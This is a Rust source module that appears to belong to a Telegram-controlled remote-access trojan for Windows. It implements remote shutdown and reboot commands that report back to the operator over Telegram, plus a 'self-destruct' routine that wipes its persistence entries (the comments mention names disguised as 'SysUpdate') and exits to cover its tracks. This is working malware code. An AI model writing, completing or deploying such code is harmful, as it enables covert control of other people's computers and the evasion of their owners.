use std::process::Command;
use reqwest::blocking::Client;
use crate::telegram::send_message;

pub fn shutdown(client: &Client) {
    let _ = Command::new("shutdown").args(["/s", "/t", "0"]).spawn();
    let _ = send_message(client, "<b>Shutdown</b>\n<pre>initiated</pre>");
}

pub fn reboot(client: &Client) {
    let _ = Command::new("shutdown").args(["/r", "/t", "0"]).spawn();
    let _ = send_message(client, "<b>Reboot</b>\n<pre>initiated</pre>");
}

pub fn kill(client: &Client) {
    let _ = send_message(client, "<b>Self-destruct</b>\n<pre>cleaning persistence...</pre>");
    // cleanup needs the name — generate same name (deterministic from exe path hash)
    // for simplicity, use a fixed cleanup that removes ALL SysUpdate-like entries
    // in production, store name in registry and read it back
    crate::features::persist::cleanup_all("cleanup");
    let _ = send_message(client, "<b>Self-destruct</b>\n<pre>done, exiting</pre>");
    std::process::exit(0);
}
